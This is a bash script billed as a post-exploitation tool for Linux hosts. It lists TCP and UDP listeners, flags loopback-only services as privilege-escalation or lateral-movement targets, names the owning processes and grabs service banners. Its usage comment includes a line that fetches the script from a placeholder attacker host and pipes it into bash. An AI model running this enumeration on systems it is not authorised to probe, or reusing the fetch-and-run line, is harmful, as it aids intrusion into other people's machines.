#!/usr/bin/env bash
#
# internal-port-enum.sh
#
# Post-exploitation internal port/service enumeration for Linux hosts.
# Enumerates TCP/UDP listeners, flags services bound only to loopback
# (127.0.0.1/::1) -- the classic "internal-only DB/service" find (e.g.
# MySQL/Postgres/Redis/Mongo bound to 127.0.0.1 only, reachable solely
# from the box itself) -- resolves owning process, and attempts a
# lightweight banner grab against common service ports. Pure bash +
# coreutils where possible; uses ss/netstat if present, falls back to
# /proc parsing, and uses nc or bash's /dev/tcp for banner grabs.
#
# Usage:
#   ./internal-port-enum.sh                # print report
#   ./internal-port-enum.sh -o ports.csv   # also write CSV
#   ./internal-port-enum.sh -n             # skip banner grabs (listing only)
#   curl -s http://ATTACKER/internal-port-enum.sh | bash
#
set -u

OUTFILE=""
SKIP_BANNERS=0
TIMEOUT_BIN="$(command -v timeout || true)"

while getopts "o:nh" opt; do
    case "$opt" in
        o) OUTFILE="$OPTARG" ;;
        n) SKIP_BANNERS=1 ;;
        h) echo "Usage: $0 [-o outfile.csv] [-n skip-banners]"; exit 0 ;;
        *) ;;
    esac
done

declare -A KNOWN_PORTS=(
    [21]="FTP" [22]="SSH" [23]="Telnet" [25]="SMTP" [53]="DNS" [80]="HTTP"
    [88]="Kerberos" [111]="RPCbind" [123]="NTP" [139]="NetBIOS-SSN"
    [143]="IMAP" [161]="SNMP" [389]="LDAP" [443]="HTTPS" [445]="SMB"
    [512]="rexec" [513]="rlogin" [514]="rsh/syslog" [636]="LDAPS"
    [873]="Rsync" [993]="IMAPS" [995]="POP3S" [1099]="Java-RMI"
    [1433]="MSSQL" [1521]="Oracle-TNS" [2049]="NFS" [2181]="Zookeeper"
    [2375]="Docker-API" [2376]="Docker-API-TLS" [27017]="MongoDB"
    [27018]="MongoDB" [3000]="Dev-HTTP(Grafana/Node)" [3128]="Squid-Proxy"
    [3306]="MySQL" [3389]="RDP" [4369]="EPMD(Erlang/RabbitMQ)"
    [5000]="Dev-HTTP/Docker-Registry" [5432]="PostgreSQL" [5601]="Kibana"
    [5672]="RabbitMQ" [5900]="VNC" [5985]="WinRM-HTTP" [5986]="WinRM-HTTPS"
    [6379]="Redis" [6443]="Kubernetes-API" [7001]="WebLogic" [8000]="Dev-HTTP"
    [8080]="HTTP-Alt" [8443]="HTTPS-Alt" [8500]="Consul" [9000]="Dev-HTTP/PHP-FPM"
    [9042]="Cassandra" [9092]="Kafka" [9200]="Elasticsearch"
    [9300]="Elasticsearch-Transport" [10000]="Webmin" [11211]="Memcached"
    [15672]="RabbitMQ-Mgmt" [25672]="RabbitMQ-Cluster" [27019]="MongoDB-Config"
    [50000]="SAP" [6000]="X11"
)

svc_name() {
    local port="$1"
    echo "${KNOWN_PORTS[$port]:-Unknown}"
}

is_internal_only() {
    local addr="$1"
    case "$addr" in
        127.0.0.1|::1|127.*) return 0 ;;
        169.254.*|fe80::*) return 0 ;;
        *) return 1 ;;
    esac
}

proc_name_for_pid() {
    local pid="$1"
    [ -z "$pid" ] || [ "$pid" = "-" ] && { echo "N/A"; return; }
    if [ -r "/proc/$pid/comm" ]; then
        cat "/proc/$pid/comm" 2>/dev/null
    else
        echo "PID $pid (need root to resolve)"
    fi
}

grab_banner() {
    local host="$1" port="$2"
    local out=""

    if [ "$host" = "0.0.0.0" ]; then host="127.0.0.1"; fi

    if command -v nc >/dev/null 2>&1; then
        case "$port" in
            80|8080|8000|8888)
                out=$(printf 'HEAD / HTTP/1.0\r\nHost: %s\r\n\r\n' "$host" | ${TIMEOUT_BIN:+$TIMEOUT_BIN 2} nc -w 2 "$host" "$port" 2>/dev/null | head -c 200)
                ;;
            *)
                out=$(${TIMEOUT_BIN:+$TIMEOUT_BIN 2} nc -w 2 "$host" "$port" </dev/null 2>/dev/null | head -c 200)
                ;;
        esac
    else
        # Pure-bash fallback via /dev/tcp (bash built-in, no nc needed).
        if exec 3<>"/dev/tcp/$host/$port" 2>/dev/null; then
            case "$port" in
                80|8080|8000|8888)
                    printf 'HEAD / HTTP/1.0\r\nHost: %s\r\n\r\n' "$host" >&3
                    ;;
            esac
            out=$(${TIMEOUT_BIN:+$TIMEOUT_BIN 2} head -c 200 <&3 2>/dev/null)
            exec 3<&- 3>&- 2>/dev/null
        else
            echo "no-connect"
            return
        fi
    fi

    out=$(echo "$out" | tr -d '\000' | tr '\n\r' '||' )
    if [ -z "$out" ]; then
        echo "connected-no-banner"
    else
        echo "$out" | cut -c1-150
    fi
}

echo "[*] Enumerating listening ports on $(hostname) ..."
echo

TMPFILE=$(mktemp "${TMPDIR:-/tmp}/portenum.XXXXXX")
trap 'rm -f "$TMPFILE"' EXIT

# --- Gather listeners: proto|laddr|port|pid ---------------------------------
if command -v ss >/dev/null 2>&1; then
    # TCP listeners
    ss -H -tlnp 2>/dev/null | awk '{print $4, $6}' | while read -r local extra; do
        addr="${local%:*}"
        port="${local##*:}"
        [ "$addr" = "$local" ] && continue
        pid=$(echo "$extra" | grep -oP 'pid=\K[0-9]+' | head -n1)
        echo "TCP|$addr|$port|${pid:-}"
    done >> "$TMPFILE"
    # UDP listeners
    ss -H -ulnp 2>/dev/null | awk '{print $4, $6}' | while read -r local extra; do
        addr="${local%:*}"
        port="${local##*:}"
        [ "$addr" = "$local" ] && continue
        pid=$(echo "$extra" | grep -oP 'pid=\K[0-9]+' | head -n1)
        echo "UDP|$addr|$port|${pid:-}"
    done >> "$TMPFILE"
elif command -v netstat >/dev/null 2>&1; then
    netstat -tlnp 2>/dev/null | awk 'NR>2 {print "TCP|"$4"|"$7}' | while IFS='|' read -r proto local pidprog; do
        addr="${local%:*}"; port="${local##*:}"
        pid="${pidprog%%/*}"
        [ "$pid" = "-" ] && pid=""
        echo "TCP|$addr|$port|$pid"
    done >> "$TMPFILE"
    netstat -ulnp 2>/dev/null | awk 'NR>2 {print "UDP|"$4"|"$6}' | while IFS='|' read -r proto local pidprog; do
        addr="${local%:*}"; port="${local##*:}"
        pid="${pidprog%%/*}"
        [ "$pid" = "-" ] && pid=""
        echo "UDP|$addr|$port|$pid"
    done >> "$TMPFILE"
else
    # Last resort: raw /proc/net parsing (no root needed for the listing itself).
    for f in /proc/net/tcp /proc/net/tcp6 /proc/net/udp /proc/net/udp6; do
        [ -r "$f" ] || continue
        proto="TCP"; case "$f" in *udp*) proto="UDP";; esac
        tail -n +2 "$f" | while read -r line; do
            local_hex=$(echo "$line" | awk '{print $2}')
            state=$(echo "$line" | awk '{print $4}')
            inode=$(echo "$line" | awk '{print $10}')
            # TCP state 0A = LISTEN; UDP has no listen state, treat 07 (unconnected) as bound.
            if [ "$proto" = "TCP" ] && [ "$state" != "0A" ]; then continue; fi
            addr_hex="${local_hex%:*}"
            port_hex="${local_hex##*:}"
            port=$((16#$port_hex))
            if [ ${#addr_hex} -eq 8 ]; then
                addr=$(printf '%d.%d.%d.%d' 0x${addr_hex:6:2} 0x${addr_hex:4:2} 0x${addr_hex:2:2} 0x${addr_hex:0:2})
            else
                addr="::"  # IPv6 hex decode omitted for brevity
            fi
            pid=$(grep -l "socket:\[$inode\]" /proc/[0-9]*/fd/* 2>/dev/null | head -n1 | sed -E 's#/proc/([0-9]+)/.*#\1#')
            echo "$proto|$addr|$port|${pid:-}"
        done >> "$TMPFILE"
    done
fi

sort -t'|' -k1,1 -k3,3n -u "$TMPFILE" -o "$TMPFILE"

if [ ! -s "$TMPFILE" ]; then
    echo "[!] No listeners found (or insufficient permissions to enumerate). Try running as root/sudo for full PID visibility."
    exit 1
fi

# --- Build report -------------------------------------------------------
printf "%-5s %-18s %-7s %-8s %-28s %-20s %-8s %s\n" "PROTO" "LOCAL_ADDR" "PORT" "INTERNAL" "LIKELY_SVC" "PROCESS" "PID" "BANNER"
printf '%s\n' "--------------------------------------------------------------------------------------------------------------------------------"

CSV_ROWS=()
INTERNAL_ROWS=()

while IFS='|' read -r proto addr port pid; do
    [ -z "$port" ] && continue
    if is_internal_only "$addr"; then internal="YES"; else internal="no"; fi
    svc=$(svc_name "$port")
    pname=$(proc_name_for_pid "$pid")

    banner="skipped"
    if [ "$SKIP_BANNERS" -eq 0 ] && [ "$proto" = "TCP" ]; then
        banner=$(grab_banner "$addr" "$port")
    fi

    line=$(printf "%-5s %-18s %-7s %-8s %-28s %-20s %-8s %s" "$proto" "$addr" "$port" "$internal" "$svc" "$pname" "${pid:-N/A}" "$banner")
    echo "$line"
    CSV_ROWS+=("$proto,$addr,$port,$internal,$svc,$pname,${pid:-N/A},\"$banner\"")
    if [ "$internal" = "YES" ]; then
        INTERNAL_ROWS+=("$line")
    fi
done < "$TMPFILE"

if [ "${#INTERNAL_ROWS[@]}" -gt 0 ]; then
    echo
    echo "[*] Internal-only / loopback-bound listeners (highest interest for privesc/lateral targets):"
    printf '%s\n' "${INTERNAL_ROWS[@]}"
fi

if [ -n "$OUTFILE" ]; then
    {
        echo "Proto,LocalAddr,Port,InternalOnly,LikelyService,Process,PID,Banner"
        printf '%s\n' "${CSV_ROWS[@]}"
    } > "$OUTFILE"
    echo
    echo "[*] Results written to $OUTFILE"
fi
